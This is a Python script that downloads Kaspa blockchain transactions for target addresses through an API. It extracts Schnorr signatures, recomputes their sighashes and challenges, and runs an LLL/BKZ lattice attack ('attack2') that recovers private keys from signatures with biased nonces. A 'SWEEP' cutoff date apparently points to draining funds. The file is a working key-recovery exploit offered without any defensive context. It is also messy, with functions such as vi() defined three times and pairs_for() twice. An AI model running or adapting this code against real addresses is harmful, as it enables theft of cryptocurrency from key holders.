import datetime
import json, struct, subprocess, time, os, sys
from hashlib import blake2b, sha256
P_=2**256-2**32-977
N=0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
G=(0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8)
def add(p,q):
    if p is None: return q
    if q is None: return p
    if p[0]==q[0] and (p[1]+q[1])%P_==0: return None
    l=(3*p[0]*p[0])*pow(2*p[1],P_-2,P_)%P_ if p==q else (q[1]-p[1])*pow(q[0]-p[0],P_-2,P_)%P_
    x=(l*l-p[0]-q[0])%P_; return (x,(l*(p[0]-x)-p[1])%P_)
def mul(k,p=G):
    r=None
    while k:
        if k&1: r=add(r,p)
        p=add(p,p); k>>=1
    return r
def kb(b): return blake2b(b,digest_size=32,key=b'TransactionSigningHash').digest()
def tag(msg):
    t=sha256(b'BIP0340/challenge').digest()
    return sha256(t+t+msg).digest()
def L(n): return struct.pack('<Q', n)
CH='qpzry9x8gf2tvdw0s3jn54khce6mua7l'
def b32decode(addr):
    d=[CH.index(c) for c in addr.split(':')[1]][:-8]
    acc=0;bits=0;out=[]
    for v in d:
        acc=(acc<<5)|v; bits+=5
        while bits>=8:
            bits-=8; out.append((acc>>bits)&255)
    return bytes(out)[1:]
BASE=os.environ.get('BASE_URL','https://api.kaspa.org')
KEY=open(os.path.expanduser('~/.nownodes_key')).read().strip()
import re
PROXY=os.environ.get('PROXY')
def kas(path):
    for _ in range(12):
        cmd=['curl','-4','-sS','-m','30']
        if PROXY: cmd+=['--proxy',PROXY]
        cmd+=['-H','api-key: '+KEY,BASE+path]
        r=subprocess.run(cmd,capture_output=True,text=True).stdout.strip()
        try:
            j=json.loads(r)
            if isinstance(j,(list,dict)):
                if isinstance(j,dict) and j.get('status')==429:
                    m=re.search(r'retry in (\d+)', str(j.get('detail','')))
                    w=int(m.group(1))+2 if m else 10
                    print(f'429 wait {w}s', flush=True)
                    time.sleep(w); continue
                return j
        except Exception: pass
        time.sleep(5)
    return None
def vi(n):
    if n<0xfd: return bytes([n])
    if n<=0xffff: return b'\xfd'+struct.pack('<H',n)
    if n<=0xffffffff: return b'\xfe'+struct.pack('<I',n)
    return b'\xff'+struct.pack('<Q',n)
def vi(n):
    if n<0xfd: return bytes([n])
    if n<=0xffff: return b'\xfd'+struct.pack('<H',n)
    if n<=0xffffffff: return b'\xfe'+struct.pack('<I',n)
    return b'\xff'+struct.pack('<Q',n)
def vi(n):
    if n<0xfd: return bytes([n])
    if n<=0xffff: return b'\xfd'+struct.pack('<H',n)
    if n<=0xffffffff: return b'\xfe'+struct.pack('<I',n)
    return b'\xff'+struct.pack('<Q',n)
def sighash(tx, idx, prev_script, amount, rev=False):
    ins=tx['inputs']; outs=tx['outputs']
    def op(i):
        h=bytes.fromhex(i['previous_outpoint_hash'])
        if rev: h=h[::-1]
        return h+struct.pack('<I', int(i['previous_outpoint_index']))
    v=int(tx.get('version') or 0)
    w=struct.pack('<H', v)
    w+=kb(b''.join(op(i) for i in ins))
    w+=kb(b''.join(struct.pack('<Q', int(i.get('sequence') or 0)) for i in ins))
    if v<1: w+=kb(b''.join(bytes([int(i.get('sig_op_count') or 0)]) for i in ins))
    w+=op(ins[idx])
    w+=struct.pack('<H',0)+L(len(prev_script))+prev_script
    w+=struct.pack('<Q', amount)
    w+=struct.pack('<Q', int(ins[idx].get('sequence') or 0))
    if v<1: w+=bytes([int(ins[idx].get('sig_op_count') or 0)])
    oh=b''
    for o in outs:
        sc=bytes.fromhex(o['script_public_key'])
        oh+=struct.pack('<Q', int(o['amount']))+struct.pack('<H',0)+L(len(sc))+sc
        if v>=1:
            cov=o.get('covenant_id')
            if cov: oh+=b'\x01'+struct.pack('<H', int(o.get('covenant_authorizing_input') or 0))+bytes.fromhex(cov)
            else: oh+=b'\x00'
    w+=kb(oh)
    w+=struct.pack('<Q', int(tx.get('lock_time') or 0))
    w+=bytes.fromhex(tx.get('subnetwork_id') or '00'*20)
    w+=struct.pack('<Q', int(tx.get('gas') or 0))
    pl=bytes.fromhex(tx.get('payload') or '')
    if (tx.get('subnetwork_id') or '00'*20)=='00'*20 and not pl: w+=b'\x00'*32
    else: w+=kb(L(len(pl))+pl)
    w+=bytes([1])
    return kb(w)

CUTS=[1672531200000,1688169600000,1704067200000,1719792000000,1735689600000]
if os.environ.get('NO_CUT'): CUTS=[0]
CUT=1704067200000
CUT=1797008400000
LIM=os.environ.get('LIM','500')
def _own(t,addr):
    return sum(1 for i in (t.get('inputs') or []) if (i.get('signature_script') or '') and i.get('previous_outpoint_address')==addr)
def _scan(addr, ps, start):
    txs=[]; seen=set(); last=start
    for _ in range(200):
        q=f'/addresses/{addr}/full-transactions-page?limit={LIM}&resolve_previous_outpoints=light'+(f'&before={last}' if last else '')
        p=kas(q)
        if not isinstance(p,list) or not p: break
        for t in p:
            k=t.get('transaction_id') or t.get('txid')
            if not k or k in seen: continue
            seen.add(k); txs.append(t)
        if sum(_own(t,addr) for t in txs)>=150: break
        nl=p[-1].get('block_time')
        if not nl or nl==last: break
        last=nl
        time.sleep(0.4)
    out=[]
    for t in txs:
        bt=t.get('block_time')
        if start and bt and bt>=start: continue
        for i,inp in enumerate(t.get('inputs') or []):
            ss=inp.get('signature_script') or ''
            if len(ss)!=132: continue
            if inp.get('previous_outpoint_address')!=addr: continue
            amt=inp.get('previous_outpoint_amount')
            if amt is None: continue
            sig=bytes.fromhex(ss)
            if sig[65]!=1: continue
            r_=sig[1:33]; s_=int.from_bytes(sig[33:65],'big')
            m=sighash(t,i,ps,int(amt))
            out.append((int.from_bytes(tag(r_+b32decode(addr)+m),'big')%N,s_))
    return out
def pairs_for(addr):
    ps=bytes([0x20])+b32decode(addr)+bytes([0xac])
    return _scan(addr,ps,None)

from fpylll import IntegerMatrix, LLL, BKZ
B2=1<<252
INV64=pow(64,-1,N)
def attack2(pairs, block):
    n=len(pairs); dim=n+2; Mw=N*B2
    A=IntegerMatrix(dim,dim)
    for i in range(n): A[i,i]=N*N
    for i in range(n): A[n,i]=N*pairs[i][0]
    A[n,n]=B2
    for i in range(n): A[n+1,i]=N*pairs[i][1]
    A[n+1,n+1]=Mw
    LLL.reduction(A)
    if block: BKZ.reduction(A, BKZ.Param(block_size=block, max_loops=3))
    out=[]
    for rr in range(dim):
        row=[A[rr,c] for c in range(dim)]
        if abs(row[n+1])!=Mw or row[n]%B2: continue
        for d in ((row[n]//B2)%N, (-row[n]//B2)%N):
            if d and d not in out: out.append(d)
    return out

def kas2(path, base):
    for _ in range(6):
        r=subprocess.run(['curl','-4','-sS','-m','30','-H','api-key: '+KEY,base+path],capture_output=True,text=True).stdout.strip()
        try:
            j=json.loads(r)
            if isinstance(j,(list,dict)):
                if isinstance(j,dict) and j.get('status')==429: time.sleep(3); continue
                return j
        except Exception: pass
        time.sleep(2)
    return None
def _scan2(addr, ps, base, lim=150):
    txs=[]; last=None; seen=set()
    for _ in range(3):
        q=f'/addresses/{addr}/full-transactions-page?limit={lim}&resolve_previous_outpoints=light'+(f'&before={last}' if last else '')
        p=kas2(q, base)
        if not isinstance(p,list) or not p: break
        for t in p:
            k=t.get('transaction_id')
            if not k or k in seen: continue
            seen.add(k); txs.append(t)
        if sum(_own(t,addr) for t in txs)>=100: break
        nl=p[-1].get('block_time')
        if not nl or nl==last: break
        last=nl
    out=[]
    for t in txs:
        for i,inp in enumerate(t.get('inputs') or []):
            ss=inp.get('signature_script') or ''
            if len(ss)!=132: continue
            if inp.get('previous_outpoint_address')!=addr: continue
            amt=inp.get('previous_outpoint_amount')
            if amt is None: continue
            sig=bytes.fromhex(ss)
            if sig[65]!=1: continue
            r_=sig[1:33]; s_=int.from_bytes(sig[33:65],'big')
            m=sighash(t,i,ps,int(amt))
            out.append((int.from_bytes(tag(r_+b32decode(addr)+m),'big')%N,s_))
    return out
SWEEP=int(datetime.datetime(2026,12,28,tzinfo=datetime.UTC).timestamp()*1000)
def pairs_for(addr):
    ps=bytes([0x20])+b32decode(addr)+bytes([0xac]); PUB=b32decode(addr)
    pr=[]; last=None
    for _ in range(4):
        p=kas(f'/addresses/{addr}/full-transactions-page?limit=500&resolve_previous_outpoints=light'+(f'&before={last}' if last else ''))
        if not isinstance(p,list) or not p: break
        for t in p:
            bt=t.get('block_time') or 0
            if bt>=SWEEP: continue
            for i,inp in enumerate(t.get('inputs') or []):
                ss=inp.get('signature_script') or ''
                if len(ss)!=132 or inp.get('previous_outpoint_address')!=addr: continue
                amt=inp.get('previous_outpoint_amount')
                if amt is None: continue
                sig=bytes.fromhex(ss); r_=sig[1:33]; s_=int.from_bytes(sig[33:65],'big')
                e=int.from_bytes(tag(r_+PUB+sighash(t,i,ps,int(amt))),'big')%N
                pr.append((e,s_))
        last=p[-1].get('block_time')
    return pr
